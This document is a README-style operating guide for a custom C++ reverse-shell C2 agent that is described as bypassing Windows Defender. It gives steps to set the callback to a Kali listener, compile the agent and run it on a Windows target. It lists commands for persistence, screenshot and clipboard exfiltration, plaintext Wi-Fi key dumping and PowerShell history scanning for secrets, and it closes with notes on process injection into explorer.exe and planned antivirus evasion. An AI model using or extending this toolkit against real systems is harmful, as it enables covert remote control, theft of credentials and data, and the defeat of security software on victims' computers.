# C2 Agent Instructions (Standalone Stage)

This guide covers configuring, compiling, and operating the custom C++ C2 Agent in standalone mode, plus exfiltrating files back to Kali.

---

## 📥 Step 0: Clone the Repository

```bash
git clone https://github.com/narkisiuria/Custom-Rshell-C2-Defender11-Bypass-Agent-Framework.git
cd Custom-Rshell-C2-Defender11-Bypass-Agent-Framework
```

## 🛠️ Step 1: Configure the Agent
Open agent/code/client.cpp and update the callback IP and port inside main() to match your Kali machine:

```cpp
serverAddr.sin_port = htons(5555);
serverAddr.sin_addr.s_addr = inet_addr("192.168.x.x"); // <-- Your Kali IP
```

## ⚙️ Step 2: Compile the Agent (Windows)
From the folder containing client.cpp, compile with MinGW:

```powershell
g++ client.cpp -o client.exe -lws2_32 -lurlmon -lgdi32 -luser32 -ladvapi32 -lwinmm -static
```

Required libraries:

-lws2_32: Winsock networking

-lurlmon: URLDownloadToFileA (download command)

-lgdi32: Screen capture / GDI (screenshot command)

-luser32: Clipboard & MessageBox APIs (getclipboard, popup)

-ladvapi32: Registry APIs (rg_persist command)

-static: Standalone executable with no external MinGW DLL dependencies

-lwinmm: needed for record library

## 🎧 Step 3: Start the Custom Listener (Kali)
Do not use raw nc if you plan to use screenshot (binary BMP transfer will corrupt the terminal). Use the included listener.py:

```bash
python3 listener.py
```

Expected output:

```text
[*] Listening on 0.0.0.0:5555...
```

## 🚀 Step 4: Execute the Agent (Windows)
Run client.exe on the Windows target:

```powershell
.\client.exe
```

If Windows Firewall prompts, allow private network access. Once connected, Kali prints the colored C2 banner and the initial prompt.

## 💻 Step 5: Command Reference
Standard Windows commands (whoami, dir, type, tasklist, etc.) work as a normal reverse shell.

Custom Commands

+ Command	Description	Example

+ sysinfo	Hostname, username, domain, Windows build (Win10/11), admin status	sysinfo

+ getip	Lists local IPv4 addresses	getip

+ persist	Copies client.exe to %APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup	persist

+ rg_persist	Adds a Registry Run key (HKCU\...\Run) pointing to the current binary	rg_persist

+ popup <msg>	Spawns a MessageBox on the target	popup hello from C2

+ popflood <msg> <count>	Spawns count popups at random screen coordinates (cap count around 20–50 to avoid thread exhaustion)	popflood test 15

+ download <url> <dest>	Downloads a file from a URL to target disk	download https://example.com/robots.txt test.txt

+ screenshot [path]	Captures the screen, writes a BMP (default screen.bmp), and streams it back to listener.py on Kali	screenshot or screenshot C:\temp\out.bmp

+ getclipboard	Reads the current Windows clipboard text and sends it to Kali	getclipboard

+ kill <pid>	Terminates the process with the given PID (checks ERROR_ACCESS_DENIED / invalid PID)	kill 28708

+ wifi	Lists saved Wi-Fi profiles (SSID) and plaintext PSKs via netsh wlan show profile ... key=clear	wifi

+ histenum	Scans PowerShell PSReadLine history (%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt) for sensitive keywords and sends matched lines	histenum

+ show cmd	Prints the command panel again	show cmd

+ exit	Closes the socket and exits the agent	exit

## 📸 Viewing Exfiltrated Screenshots (Kali)
When you run screenshot, listener.py saves the transferred BMP in your current directory:

```bash
ls -lh screen.bmp
xdg-open screen.bmp
```

## 🧪 Testing Examples
Clipboard:

On Windows: echo "clipboard test" | clip

On Kali C2: getclipboard

Kill a process:

On Windows: tasklist | findstr notepad

On Kali C2: kill <PID>

Screenshot exfil:

On Kali C2: screenshot

Wait for [+] Saved file: screen.bmp

Wi-Fi keys:

On Kali C2: wifi

PowerShell history scan:

Run a few commands in PowerShell first so the history file gets written

On Kali C2: histenum

## ⚠️ Stage 2 Note (Loader / Donut)
The standalone .exe runs cleanly when tested directly against Defender. When weaponized through Donut + the C Loader (VirtualAllocEx + CreateRemoteThread into explorer.exe), Defender's behavioral engine flags the injection/PE-mapping behavior. Evasion upgrades (APC injection / direct syscalls / removing Donut bypass flags) are part of the next stage.
